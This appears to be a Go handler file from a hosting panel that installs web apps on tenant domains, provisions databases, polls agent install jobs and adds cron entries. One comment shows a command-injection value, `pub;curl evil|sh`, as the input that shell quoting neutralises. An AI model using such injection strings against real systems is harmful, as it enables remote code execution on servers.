package account

import (
	"context"
	"database/sql"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"net/http"
	"path"
	"strings"
	"time"

	"github.com/go-chi/chi/v5"
	"github.com/google/uuid"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	agentv1 "github.com/pidginhost/ph-panel-agent/gen/proto/agent/v1"

	"github.com/pidginhost/ph-panel/core/internal/appmanifest"
	"github.com/pidginhost/ph-panel/core/internal/httputil"
	mw "github.com/pidginhost/ph-panel/core/internal/middleware"
	"github.com/pidginhost/ph-panel/core/internal/models"
	"github.com/pidginhost/ph-panel/core/internal/repo"
	"github.com/pidginhost/ph-panel/core/internal/service"
	"github.com/pidginhost/ph-panel/pkg/agentclient"
)

// ListInstallableApps returns the enabled app catalog entries in their
// tenant-safe projection (setup/fetch/env fields omitted).
func (h *Handler) ListInstallableApps(w http.ResponseWriter, r *http.Request) {
	rows, err := h.appCatalog.ListEnabled(r.Context())
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "apps_catalog_list_failed")
		return
	}
	views := make([]appmanifest.TenantApp, 0, len(rows))
	for _, row := range rows {
		views = append(views, row.Manifest.TenantView())
	}
	httputil.RespondJSON(w, http.StatusOK, map[string]any{"apps": views})
}

// ListInstalledApps returns the apps installed on a domain owned by
// the authenticated account.
func (h *Handler) ListInstalledApps(w http.ResponseWriter, r *http.Request) {
	accountID := mw.AccountIDFromCtx(r.Context())
	domainID, err := uuid.Parse(chi.URLParam(r, "domainID"))
	if err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_domain_id")
		return
	}
	domain, err := h.domains.FindByID(r.Context(), domainID)
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "domain_lookup_failed")
		return
	}
	if domain == nil || domain.AccountID != accountID || domain.Status == models.DomainStatusDeleted {
		httputil.RespondError(w, http.StatusNotFound, "domain_not_found")
		return
	}

	items, err := h.installedApps.ListByDomain(r.Context(), domainID)
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "installed_apps_list_failed")
		return
	}
	if items == nil {
		items = []models.InstalledApp{}
	}
	httputil.RespondJSON(w, http.StatusOK, map[string]any{"apps": items})
}

// dbChoice selects where a database-backed install stores its data.
// Source "" / "new" provisions a fresh per-install database (default).
// Source "existing" installs into an existing tenant-owned database the
// caller names, isolated by a generated table prefix; it requires a
// prefix-capable (shared) manifest and a tenant-supplied password.
type dbChoice struct {
	Source     string `json:"source"`
	DatabaseID string `json:"database_id"`
	Password   string `json:"password"`
}

// installAppRequest is the body the SPA submits to the generic install endpoint.
type installAppRequest struct {
	// Inputs carries the tenant-supplied values matched against the manifest's
	// InputField schema. Any required field absent here causes a 422.
	Inputs map[string]string `json:"inputs"`
	// Path is the optional sub-path under the domain's docroot (e.g. "/blog").
	// Empty / "/" means install at the domain root.
	Path string `json:"path"`
	// SizingLevel selects a preset from the manifest's Sizing table (e.g. "small").
	// An empty value uses the manifest's Default.
	SizingLevel string    `json:"sizing_level"`
	Database    *dbChoice `json:"database,omitempty"`
}

// installSubdomainAppRequest is the body for subdomain app installs.
// No path field — subdomain installs always target the subdomain root.
type installSubdomainAppRequest struct {
	Inputs      map[string]string `json:"inputs"`
	SizingLevel string            `json:"sizing_level"`
	Database    *dbChoice         `json:"database,omitempty"`
}

// sizingOrEmpty returns the map as-is, or an empty map if it is nil.
// AgentV1 proto map fields reject nil; passing an empty map is idiomatic.
func sizingOrEmpty(m map[string]string) map[string]string {
	if m == nil {
		return map[string]string{}
	}
	return m
}

// sharedDBName returns the per-tenant shared database name/user derived from the
// account UUID (tenant_id). Always a valid, ≤32-char SQL identifier, collision-free.
// IMPORTANT: this derivation must remain byte-identical to the agent's
// db.SharedDatabaseName, and dbident reserves its shape for tenant-chosen names.
func sharedDBName(tenantID string) string {
	hex := strings.ReplaceAll(tenantID, "-", "") // UUID "2b17..-..-.." -> 32 hex chars
	if len(hex) > 12 {
		hex = hex[:12]
	}
	return "shared_" + hex // e.g. "shared_2b17e0e55411" (19 chars)
}

// installTarget captures the resolved site coordinates for an app install.
// SubdomainID is nil for domain-level installs; non-nil for subdomain installs.
type installTarget struct {
	DomainID     uuid.UUID
	SubdomainID  *uuid.UUID
	SiteDomain   string // hostname sent to the agent (domain.Name or <prefix>.<parent>)
	DocumentRoot string // absolute docroot passed to the agent
	SiteURL      string // scheme://SiteDomain[/installPath]
	InstallPath  string // "" for domain/subdomain root
}

// runAppInstall executes the shared install orchestration for both domain and
// subdomain installs. The caller resolves the installTarget (coordinates) and
// account, then hands off here. Writes the HTTP response.
func (h *Handler) runAppInstall(
	w http.ResponseWriter, r *http.Request,
	accountID uuid.UUID, account *models.Account,
	t installTarget, slug string, inputs map[string]string, sizingLevel string,
	choice dbChoice,
) {
	// Resolve and validate the manifest.
	rec, err := h.appCatalog.FindBySlug(r.Context(), slug)
	if err != nil || rec == nil || !rec.Enabled {
		httputil.RespondError(w, http.StatusNotFound, "app_not_found")
		return
	}
	m := rec.Manifest

	// Validate tenant-supplied inputs against the manifest schema.
	if errs := m.ValidateInputs(inputs); errs.HasErrors() {
		errs.Respond(w)
		return
	}

	// Pre-flight: reject an unsupported database engine before any provisioning.
	if m.Requirements.Database != nil && m.Requirements.Database.Required {
		engine := m.Requirements.Database.Engine
		if engine == "" {
			engine = "mariadb"
		}
		switch engine {
		case "mariadb", "mysql", "postgres", "postgresql":
			// allowed
		default:
			httputil.RespondError(w, http.StatusUnprocessableEntity, "unsupported_database_engine")
			return
		}
	}

	// Dedup: reject if an install already exists at (target, installPath).
	if t.SubdomainID == nil {
		existing, _ := h.installedApps.FindByDomainPath(r.Context(), t.DomainID, t.InstallPath)
		if existing != nil {
			httputil.RespondError(w, http.StatusConflict, "install_already_exists_at_path")
			return
		}
	} else {
		existing, _ := h.installedApps.FindBySubdomainPath(r.Context(), *t.SubdomainID, t.InstallPath)
		if existing != nil {
			httputil.RespondError(w, http.StatusConflict, "install_already_exists_at_path")
			return
		}
	}

	// An application in a static site's root would be replaced by its next
	// deploy. Asked here so a refused install provisions nothing; asked
	// again under the account lock where the row is inserted.
	if t.SubdomainID == nil {
		if err := service.RefuseStaticSite(r.Context(), h.db, t.DomainID); err != nil {
			respondInstallTargetError(w, err)
			return
		}
	}

	// Verify the account is placed on a node.
	if account.NodeID == nil {
		httputil.RespondError(w, http.StatusConflict, "account_not_placed_on_node")
		return
	}

	// Resolve the tenant username for agent requests.
	user, err := h.users.FindByID(r.Context(), account.UserID)
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "user_lookup_failed")
		return
	}
	username := ""
	if user != nil {
		username = user.Username
	}
	if username == "" {
		httputil.RespondError(w, http.StatusInternalServerError, "user_lookup_failed")
		return
	}

	// Step 0: ensure the tenant exists on the agent (idempotent; "already exists" tolerated).
	// We need a domain for the tenant CREATE RPC — use the domain resolved by the caller
	// (for subdomain installs this is the parent domain).
	domain, err := h.domains.FindByID(r.Context(), t.DomainID)
	if err != nil || domain == nil {
		httputil.RespondError(w, http.StatusInternalServerError, "domain_lookup_failed")
		return
	}
	tenantCreate, err := h.tenants.TenantCreateRequest(r.Context(), accountID, account, username, domain)
	if err != nil {
		slog.Error("app install: tenant state load failed", "account_id", accountID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		httputil.RespondError(w, http.StatusInternalServerError, "tenant_state_load_failed")
		return
	}
	tenantCtx, tenantCancel := context.WithTimeout(r.Context(), 30*time.Second)
	defer tenantCancel()
	tenantResult, tenantErr := h.applyPusher.PushWithRetry(tenantCtx, *account.NodeID, tenantCreate, service.DefaultRetryPolicy())
	if tenantErr == nil && tenantResult != nil && !tenantResult.Success {
		if !strings.Contains(strings.ToLower(tenantResult.Message), "exists") &&
			!strings.Contains(strings.ToLower(tenantResult.Message), "already") {
			slog.Error("app install: tenant create rejected", "account_id", accountID, "agent_message", tenantResult.Message) // #nosec G706 -- slog JSON handler escapes structured values
			httputil.RespondError(w, http.StatusBadGateway, "tenant_provision_rejected: "+tenantResult.Message)
			return
		}
	} else if tenantErr != nil {
		slog.Error("app install: tenant create failed", "account_id", accountID, "error", tenantErr) // #nosec G706 -- slog JSON handler escapes structured values
		httputil.RespondError(w, http.StatusBadGateway, "tenant_provision_failed")
		return
	}

	// Step 1 (conditional): provision a database when the manifest requires one.
	var dbMap map[string]string
	var dbID *uuid.UUID
	var sharedDatabase bool
	var sharedRow *models.Database
	var dbOwned bool // true only for the create-new (default) branch

	if m.Requirements.Database != nil && m.Requirements.Database.Required {
		// Resolve the engine once; both branches need it.
		engine := m.Requirements.Database.Engine
		if engine == "" {
			engine = "mariadb"
		}

		// Generate a unique table prefix for this install so multiple installs
		// can coexist without colliding on table names.
		// Format: wp_<8 lowercase base32 chars>_ — always starts with a letter,
		// ends with _, contains only [a-z2-7_].
		tablePrefix, err := dbIdent("wp_", 8)
		if err != nil {
			httputil.RespondError(w, http.StatusInternalServerError, "table_prefix_generation_failed")
			return
		}
		tablePrefix += "_"

		switch strings.ToLower(strings.TrimSpace(choice.Source)) {
		case "existing":
			// Install into a database the tenant already owns, isolated by the
			// generated table prefix. Requires a prefix-capable manifest so a
			// non-prefixing app cannot collide with other installs in the DB.
			if !m.Requirements.Database.Shared {
				httputil.RespondError(w, http.StatusUnprocessableEntity, "app_does_not_support_existing_database")
				return
			}
			dbUUID, perr := uuid.Parse(strings.TrimSpace(choice.DatabaseID))
			if perr != nil {
				httputil.RespondError(w, http.StatusBadRequest, "invalid_database_id")
				return
			}
			existingDB, derr := h.databases.FindByID(r.Context(), dbUUID)
			if derr != nil {
				httputil.RespondError(w, http.StatusInternalServerError, "db_record_lookup_failed")
				return
			}
			if existingDB == nil || existingDB.AccountID != accountID {
				httputil.RespondError(w, http.StatusNotFound, "database_not_found")
				return
			}
			if normalizeDBEngine(existingDB.Engine) != normalizeDBEngine(engine) {
				httputil.RespondError(w, http.StatusUnprocessableEntity, "database_engine_mismatch")
				return
			}
			pass := strings.TrimSpace(choice.Password)
			if pass == "" {
				httputil.RespondError(w, http.StatusUnprocessableEntity, "database_password_required")
				return
			}
			dbMap = map[string]string{
				"name":         existingDB.Name,
				"user":         existingDB.Username,
				"password":     pass,
				"host":         h.tenantDBHost(r.Context(), account, engine),
				"table_prefix": tablePrefix,
			}
			id := existingDB.ID
			dbID = &id
			// No plan-check, no Database CREATE, no databases row: nothing to roll back.

		case "managed":
			sharedName := sharedDBName(accountID.String())
			sharedRow = &models.Database{
				AccountID: accountID,
				Name:      sharedName,
				Engine:    engine,
				Username:  sharedName,
			}

			// Only table_prefix goes in dbMap; agent fills credentials from its own store.
			dbMap = map[string]string{
				"table_prefix": tablePrefix,
			}
			sharedDatabase = true

		default:
			// Per-install database branch.
			dbName, err := dbIdent("app_", 13)
			if err != nil {
				httputil.RespondError(w, http.StatusInternalServerError, "db_name_generation_failed")
				return
			}
			dbUser, err := dbIdent("app_", 13)
			if err != nil {
				httputil.RespondError(w, http.StatusInternalServerError, "db_user_generation_failed")
				return
			}
			dbPass, err := randomPassword(24)
			if err != nil {
				httputil.RespondError(w, http.StatusInternalServerError, "db_pass_generation_failed")
				return
			}

			// databases has UNIQUE(domain_id, install_path). Domain installs key by
			// the URL path; subdomain installs share the parent's domain_id and would
			// all collide on install_path="" — so key the row by the subdomain's
			// docroot (unique per subdomain), which also survives subdomain deletes.
			domainIDptr := t.DomainID
			dbInstallPath := t.InstallPath
			if t.SubdomainID != nil {
				dbInstallPath = t.DocumentRoot
			}
			dbRow := &models.Database{
				AccountID:   accountID,
				DomainID:    &domainIDptr,
				InstallPath: dbInstallPath,
				Name:        dbName,
				Engine:      engine,
				Username:    dbUser,
			}
			// CREATE replaces a matching database in the node's desired state.
			// A database missing from the panel may still exist there.
			checkCtx, cancelCheck := context.WithTimeout(r.Context(), 10*time.Second)
			_, checkErr := h.applyPusher.GetResource(checkCtx, *account.NodeID, accountID.String(), "database", dbName)
			cancelCheck()
			if status.Code(checkErr) != codes.NotFound {
				slog.Error("app install: database name not confirmed free", "account_id", accountID, "error", checkErr)
				httputil.RespondError(w, http.StatusBadGateway, "db_provision_failed")
				return
			}
			addDatabase := h.limits.AddSiteDatabase
			if t.SubdomainID != nil {
				addDatabase = h.limits.AddDatabase
			}
			if err := addDatabase(r.Context(), dbRow); err != nil {
				if respondLimitError(w, err) {
					return
				}
				if errors.Is(err, service.ErrStaticSiteEnabled) {
					respondInstallTargetError(w, err)
					return
				}
				httputil.RespondError(w, http.StatusInternalServerError, "db_record_create_failed")
				return
			}
			dbOwned = true

			dbCtx, dbCancel := context.WithTimeout(r.Context(), 30*time.Second)
			defer dbCancel()
			dbChangeReq := &agentv1.ChangeRequest{
				TenantId: accountID.String(),
				Type:     agentv1.ChangeType_CREATE,
				Change: &agentv1.ChangeRequest_Database{Database: &agentv1.Database{
					Name:     dbName,
					Engine:   engine,
					Username: dbUser,
					Password: dbPass,
				}},
			}
			dbResult, err := h.applyPusher.PushWithRetry(dbCtx, *account.NodeID, dbChangeReq, service.DefaultRetryPolicy())
			if err != nil {
				slog.Error("app install: db push failed", "account_id", accountID, "site_domain", t.SiteDomain, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
				h.rollbackInstallDatabase(r.Context(), accountID, *account.NodeID, dbRow.ID, uuid.Nil)
				httputil.RespondError(w, http.StatusBadGateway, "db_provision_failed")
				return
			}
			if !dbResult.GetSuccess() {
				slog.Error("app install: db push rejected", "account_id", accountID, "agent_message", dbResult.GetMessage()) // #nosec G706 -- slog JSON handler escapes structured values
				h.rollbackInstallDatabase(r.Context(), accountID, *account.NodeID, dbRow.ID, uuid.Nil)
				httputil.RespondError(w, http.StatusBadGateway, "db_provision_rejected")
				return
			}

			dbHost := h.tenantDBHost(r.Context(), account, engine)
			dbMap = map[string]string{
				"name":         dbName,
				"user":         dbUser,
				"password":     dbPass,
				"host":         dbHost,
				"table_prefix": tablePrefix,
			}
			id := dbRow.ID
			dbID = &id
		}
	} else {
		dbMap = map[string]string{}
		dbID = nil
	}

	// Step 2: kick off the async install on the agent. The RPC just starts the
	// background goroutine on the agent and returns a job_id immediately — the
	// 240s synchronous ceiling is gone. 30s is ample for the gRPC round-trip.
	// Resolve the agent before taking the account lock. A pool lookup from
	// inside the transaction could deadlock when waiting creates fill it.
	client, err := h.applyPusher.ProvisioningClient(r.Context(), *account.NodeID)
	if err != nil {
		slog.Error("app install: agent dial failed", "account_id", accountID, "error", err)
		if dbOwned {
			h.rollbackInstallDatabase(r.Context(), accountID, *account.NodeID, *dbID, uuid.Nil)
		}
		httputil.RespondError(w, http.StatusBadGateway, "install_failed")
		return
	}
	defer func() {
		if err := client.Close(); err != nil {
			slog.Warn("app install: close agent client", "account_id", accountID, "error", err)
		}
	}()
	installReq := &agentv1.InstallAppRequest{
		TenantId:       accountID.String(),
		Username:       username,
		Slug:           m.Slug,
		Version:        m.Version,
		DocumentRoot:   t.DocumentRoot,
		SiteDomain:     t.SiteDomain,
		SiteUrl:        t.SiteURL,
		Inputs:         m.CleanInputs(inputs),
		Db:             dbMap,
		Sizing:         sizingOrEmpty(m.ResolveSizing(sizingLevel)),
		SharedDatabase: sharedDatabase,
	}
	folder := installReq.DocumentRoot
	row := &models.InstalledApp{
		AccountID:     accountID,
		DomainID:      t.DomainID,
		SubdomainID:   t.SubdomainID,
		AppSlug:       m.Slug,
		AppVersion:    m.Version,
		InstallPath:   t.InstallPath,
		DocumentRoot:  &folder,
		DatabaseID:    dbID,
		DatabaseOwned: dbOwned,
		Status:        "installing",
	}
	if sharedRow != nil {
		// The shared database path keeps the node call under the account
		// lock it holds to reuse or create the shared database, so a failed
		// first install cannot remove a concurrent install's database.
		failureStatus, failureCode := http.StatusInternalServerError, "db_record_create_failed"
		err = h.limits.WithSharedDatabase(r.Context(), sharedRow, func(tx *sql.Tx) error {
			row.DatabaseID = &sharedRow.ID
			if t.SubdomainID == nil {
				if err := service.RefuseStaticSite(r.Context(), tx, t.DomainID); err != nil {
					failureStatus, failureCode = installRowError(err)
					return err
				}
			}
			installCtx, cancelInstall := context.WithTimeout(r.Context(), 30*time.Second)
			defer cancelInstall()
			resp, err := client.InstallApp(installCtx, installReq)
			if err != nil {
				slog.Error("app install: agent rpc failed", "account_id", accountID, "site_domain", t.SiteDomain, "slug", m.Slug, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
				failureStatus, failureCode = http.StatusBadGateway, "install_failed"
				return err
			}
			row.AgentJobID = resp.GetJobId()
			if err := repo.NewInstalledAppRepo(tx).Create(r.Context(), row); err != nil {
				slog.Error("app install: record create failed", "account_id", accountID, "site_domain", t.SiteDomain, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
				failureStatus, failureCode = installRowError(err)
				return err
			}
			return nil
		})
		if err != nil {
			if respondLimitError(w, err) {
				return
			}
			httputil.RespondError(w, failureStatus, failureCode)
			return
		}
	} else if !h.startInstall(w, r, client, installReq, row, t, dbOwned) {
		return
	}

	targetID := t.DomainID.String()
	if t.SubdomainID != nil {
		targetID = t.SubdomainID.String()
	}
	h.audit.Log(r, models.AuditCreate, "app_install", targetID, map[string]string{
		"slug":        m.Slug,
		"path":        t.InstallPath,
		"site_domain": t.SiteDomain,
	})

	// Return 202 Accepted with the installing row so the client has the id
	// to poll the status endpoint.
	httputil.RespondJSON(w, http.StatusAccepted, row)
}

// InstallStatus polls the agent for the current state of an async install and
// finalizes the panel row (ready+url+cron, or failed+db-rollback) on first
// terminal state. When the agent cannot tell how the install ended, the row
// becomes unconfirmed and nothing is deleted. Subsequent calls on a terminal
// row are idempotent — the stored state is returned directly without
// re-contacting the agent.
func (h *Handler) InstallStatus(w http.ResponseWriter, r *http.Request) {
	accountID := mw.AccountIDFromCtx(r.Context())
	installID, err := uuid.Parse(chi.URLParam(r, "installID"))
	if err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_install_id")
		return
	}

	row, err := h.installedApps.FindByID(r.Context(), installID)
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "install_lookup_failed")
		return
	}
	if row == nil || row.AccountID != accountID {
		httputil.RespondError(w, http.StatusNotFound, "install_not_found")
		return
	}

	// Terminal rows are returned directly — idempotent, no agent call.
	if row.Status != "installing" {
		httputil.RespondJSON(w, http.StatusOK, row)
		return
	}

	// No job id: the node is still being asked, or the panel stopped, could
	// not store the answer, or got none it could read. There is nothing to
	// ask the node; the row ends once the node's own limit on an install
	// has passed (InstallStartTimeout).
	if row.AgentJobID == "" {
		if _, err := h.installedApps.EndAbandoned(r.Context(), installID); err != nil {
			httputil.RespondError(w, http.StatusInternalServerError, "install_update_failed")
			return
		}
		h.respondStoredInstall(w, r, installID)
		return
	}

	// Still installing — check with the agent.
	account, err := h.accounts.FindByID(r.Context(), accountID)
	if err != nil || account == nil {
		httputil.RespondError(w, http.StatusInternalServerError, "account_lookup_failed")
		return
	}
	if account.NodeID == nil {
		// No node to ask: the install may have succeeded before the account left it.
		h.respondUnconfirmedInstall(w, r, row)
		return
	}
	if h.applyPusher == nil {
		httputil.RespondError(w, http.StatusServiceUnavailable, "agent_dialer_not_configured")
		return
	}

	st, err := h.applyPusher.InstallAppStatus(r.Context(), *account.NodeID, &agentv1.InstallAppStatusRequest{
		JobId: row.AgentJobID,
	})
	if err != nil {
		// Transient RPC error — do NOT mark failed. Let the client re-poll.
		slog.Warn("install status: agent rpc error (transient)", "install_id", installID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		httputil.RespondError(w, http.StatusBadGateway, "agent_rpc_error")
		return
	}

	switch {
	case st.GetState() == agentv1.InstallJobState_RUNNING:
		// Still running — return the current (installing) row unchanged.
		httputil.RespondJSON(w, http.StatusOK, row)
		return

	case installSucceeded(row, st):
		if errCode := h.markInstallReady(r.Context(), account, row, st); errCode != "" {
			httputil.RespondError(w, http.StatusInternalServerError, errCode)
			return
		}

		// Re-fetch for DB-stamped updated_at regardless of who won the race.
		if fresh, ferr := h.installedApps.FindByID(r.Context(), installID); ferr == nil && fresh != nil {
			row = fresh
		}
		httputil.RespondJSON(w, http.StatusOK, row)
		return

	case installFailed(row, st):
		// An install with its own new database for which the node found an earlier
		// install of the app in the folder has failed too: it wrote nothing, and
		// the files there do not use that database. Any other failure may have
		// left files.
		if st.GetAlreadyInstalled() {
			slog.Warn("install status: the folder already holds an install of the app; nothing was installed", "install_id", installID, "slug", row.AppSlug) // #nosec G706 -- slog JSON handler escapes structured values
		}
		if err := h.rollBackInstall(r.Context(), *account.NodeID, row, st.GetAlreadyInstalled()); err != nil {
			slog.Error("install status: failed state not stored", "install_id", installID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
			httputil.RespondError(w, http.StatusInternalServerError, "app_install_state_unknown")
			return
		}
		h.respondStoredInstall(w, r, installID)

	default:
		// The node does not know the job: it restarted, or the job ended long ago.
		h.respondUnconfirmedInstall(w, r, row)
	}
}

// respondUnconfirmedInstall stores that nobody can tell how the install of
// row ended, and answers with the row. The site may work, so nothing is
// deleted, its database included: only the uninstall removes that.
func (h *Handler) respondUnconfirmedInstall(w http.ResponseWriter, r *http.Request, row *models.InstalledApp) {
	slog.Warn("install status: the outcome is unknown; keeping the database", "install_id", row.ID, "slug", row.AppSlug) // #nosec G706 -- slog JSON handler escapes structured values
	if _, err := h.installedApps.MarkEnded(r.Context(), row.ID, "unconfirmed", false); err != nil {
		slog.Error("install status: unconfirmed state not stored", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		httputil.RespondError(w, http.StatusInternalServerError, "app_install_state_unknown")
		return
	}
	h.respondStoredInstall(w, r, row.ID)
}

// respondStoredInstall answers with the stored row: another request may have
// stored the outcome first.
func (h *Handler) respondStoredInstall(w http.ResponseWriter, r *http.Request, id uuid.UUID) {
	if row := h.storedInstall(w, r, id); row != nil {
		httputil.RespondJSON(w, http.StatusOK, row)
	}
}

// Reload an already authorized install after a conditional update. A
// concurrent request may have ended or removed it first.
func (h *Handler) storedInstall(w http.ResponseWriter, r *http.Request, id uuid.UUID) *models.InstalledApp {
	row, err := h.installedApps.FindByID(r.Context(), id)
	if err != nil {
		httputil.RespondError(w, http.StatusInternalServerError, "install_lookup_failed")
		return nil
	}
	if row == nil {
		httputil.RespondError(w, http.StatusNotFound, "install_not_found")
		return nil
	}
	return row
}

// The rollback has a bound of its own, as it does not end with the request.
// The node's is shorter, so that the panel can still delete its record.
const (
	installRollbackLimit = 45 * time.Second
	databaseDropLimit    = 30 * time.Second
)

// rollBackInstall stores that the install of row failed, as the node has
// confirmed, and drops the database created for it. Databases that were there
// before (DatabaseOwned=false) are never dropped. The failure is stored first
// and the panel's record of the database goes last, only when the node has
// dropped it: wherever this stops, the entry is failed and still has the
// database for its uninstall to remove. Nothing is dropped when another
// request stored the outcome first.
func (h *Handler) rollBackInstall(ctx context.Context, nodeID uuid.UUID, row *models.InstalledApp, wroteNothing bool) error {
	ctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), installRollbackLimit)
	defer cancel()
	stored, err := h.installedApps.MarkEnded(ctx, row.ID, "failed", wroteNothing)
	if err != nil {
		return err
	}
	if !stored || !row.DatabaseOwned || row.DatabaseID == nil {
		return nil
	}
	h.rollbackInstallDatabase(ctx, row.AccountID, nodeID, *row.DatabaseID, row.ID)
	return nil
}

// installSucceeded reports whether the node has finished the install of row.
// An install with its own new database for which the node found the app
// already in the folder has not: those files do not use that database.
func installSucceeded(row *models.InstalledApp, st *agentv1.InstallAppStatusResponse) bool {
	return st.GetState() == agentv1.InstallJobState_SUCCEEDED && st.GetFound() &&
		(!st.GetAlreadyInstalled() || !row.DatabaseOwned)
}

// installFailed reports whether the node knows the install of row and says
// that it did not succeed. Without that, nothing of it may be deleted.
func installFailed(row *models.InstalledApp, st *agentv1.InstallAppStatusResponse) bool {
	return st.GetFound() && !installSucceeded(row, st) &&
		(st.GetState() == agentv1.InstallJobState_FAILED || st.GetState() == agentv1.InstallJobState_SUCCEEDED)
}

// markInstallReady stores that the node has finished the install of row and
// adds the app's cron jobs. It returns an error code, empty when all is well.
func (h *Handler) markInstallReady(ctx context.Context, account *models.Account, row *models.InstalledApp, st *agentv1.InstallAppStatusResponse) string {
	// Everything the cron jobs need is read before the install is marked
	// ready: they are added only once, so a failed read must leave the
	// install for the next poll.
	jobs, errCode := h.manifestCronJobs(ctx, account, row)
	if errCode != "" {
		slog.Warn("install status: cron jobs could not be prepared; leaving the install for the next poll", "install_id", row.ID, "slug", row.AppSlug, "error_code", errCode) // #nosec G706 -- slog JSON handler escapes structured values
		return errCode
	}

	// A concurrent uninstall must never see ready before the jobs it
	// needs to remove. The conditional update elects one writer.
	tx, err := h.db.BeginTx(ctx, nil)
	if err != nil {
		slog.Error("install status: begin finalization", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		return "install_update_failed"
	}
	defer tx.Rollback() //nolint:errcheck
	ok, err := repo.NewInstalledAppRepo(tx).MarkReady(ctx, row.ID, st.GetUrl(), st.GetAlreadyInstalled())
	if err != nil {
		slog.Error("install status: MarkReady failed", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		return "install_update_failed"
	}
	if !ok {
		return ""
	}
	crons := h.cronJobsInTx(tx)
	created := jobs[:0]
	for _, job := range jobs {
		// Individual manifest entries are best effort. Isolate an insert
		// error so it cannot abort the rest of the transaction.
		if _, err := tx.ExecContext(ctx, "SAVEPOINT cron_entry"); err != nil {
			slog.Error("install status: save cron entry", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
			return "install_update_failed"
		}
		if err := crons.Create(ctx, job); err != nil {
			slog.Warn("install status: cron job create failed", "install_id", row.ID, "slug", row.AppSlug, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
			if _, err := tx.ExecContext(ctx, "ROLLBACK TO SAVEPOINT cron_entry"); err != nil {
				slog.Error("install status: roll back cron entry", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
				return "install_update_failed"
			}
			continue
		}
		created = append(created, job)
	}
	if err := tx.Commit(); err != nil {
		slog.Error("install status: commit finalization", "install_id", row.ID, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		return "install_update_failed"
	}
	for _, job := range created {
		h.events.Emit(ctx, service.Event{Type: service.EventCronJobCreated, AccountID: row.AccountID, CronJob: job})
	}
	return ""
}

// manifestCronJobs prepares the cron jobs the app's manifest asks for, or
// returns the error code of the read that failed. The manifest is read again
// because the install ran on another request. An app that left the catalog,
// or an install whose folder is unknown, gets none.
func (h *Handler) manifestCronJobs(ctx context.Context, account *models.Account, row *models.InstalledApp) ([]*models.CronJob, string) {
	rec, err := h.appCatalog.FindBySlug(ctx, row.AppSlug)
	if err != nil {
		return nil, "app_lookup_failed"
	}
	if rec == nil || len(rec.Manifest.Cron) == 0 {
		return nil, ""
	}
	domain, err := h.domains.FindByID(ctx, row.DomainID)
	if err != nil {
		return nil, "domain_lookup_failed"
	}
	if domain == nil {
		return nil, ""
	}
	scheme := "http"
	if domain.SSLEnabled {
		scheme = "https"
	}
	// The commands run in the folder the install went to, not in the domain's
	// current root, which may have changed since. The site URL comes from the
	// stored domain + install_path; for subdomain installs row.InstallPath is
	// always "".
	siteURL := scheme + "://" + domain.Name + row.InstallPath
	var sub *models.Subdomain
	if row.SubdomainID != nil {
		sub, err = h.subdomains.FindByID(ctx, *row.SubdomainID)
		if err != nil || sub == nil {
			return nil, "subdomain_lookup_failed"
		}
		siteURL = scheme + "://" + sub.Prefix + "." + domain.Name
	}
	docroot, known := installFolder(row, sub)
	if !known {
		slog.Warn("install status: folder of the install unknown; skipping manifest cron entries", "install_id", row.ID, "slug", row.AppSlug) // #nosec G706 -- slog JSON handler escapes structured values
		return nil, ""
	}
	// Cron's working directory is not the tenant home.
	docroot = domainDocumentRootOrDefault(docroot)
	if !path.IsAbs(docroot) {
		docroot = path.Join(account.HomeDir, docroot)
	}
	var jobs []*models.CronJob
	for i := range rec.Manifest.Cron {
		c := rec.Manifest.Cron[i]
		cmd := renderCronCommand(c.Command, docroot, siteURL)
		if validateCronSchedule(c.Schedule) != "" || strings.TrimSpace(cmd) == "" ||
			len(cmd) > maxCronCommandLen || containsCronLineBreak(cmd) || containsCronLineBreak(c.Comment) {
			slog.Warn("install status: skipping invalid manifest cron entry", "install_id", row.ID, "slug", row.AppSlug, "index", i) // #nosec G706 -- slog JSON handler escapes structured values
			continue
		}
		jobs = append(jobs, &models.CronJob{
			AccountID:      row.AccountID,
			Schedule:       strings.TrimSpace(c.Schedule),
			Command:        strings.TrimSpace(cmd),
			Comment:        strings.TrimSpace(c.Comment),
			Enabled:        true,
			InstalledAppID: &row.ID,
		})
	}
	return jobs, ""
}

// shellSingleQuote wraps s in single quotes (escaping embedded single quotes as
// '\”) so the value is one inert shell token — no metacharacter interpretation.
// Example: `pub;curl evil|sh` → `'pub;curl evil|sh'`
// Example: `a'b`              → `'a'\”b'`
func shellSingleQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// renderCronCommand substitutes the operator-curated cron command's {{ docroot }}
// and {{ site.url }} placeholders. Tenant-controlled values are shell-single-quoted
// before substitution so that shell metacharacters in the docroot or URL cannot
// execute additional commands when the crontab line is evaluated by /bin/sh.
func renderCronCommand(cmd, docroot, siteURL string) string {
	dq := shellSingleQuote(docroot)
	sq := shellSingleQuote(siteURL)
	cmd = strings.ReplaceAll(cmd, "{{ docroot }}", dq)
	cmd = strings.ReplaceAll(cmd, "{{docroot}}", dq)
	cmd = strings.ReplaceAll(cmd, "{{ site.url }}", sq)
	cmd = strings.ReplaceAll(cmd, "{{site.url}}", sq)
	return cmd
}

// InstallApp is the generic one-click app installer. It orchestrates:
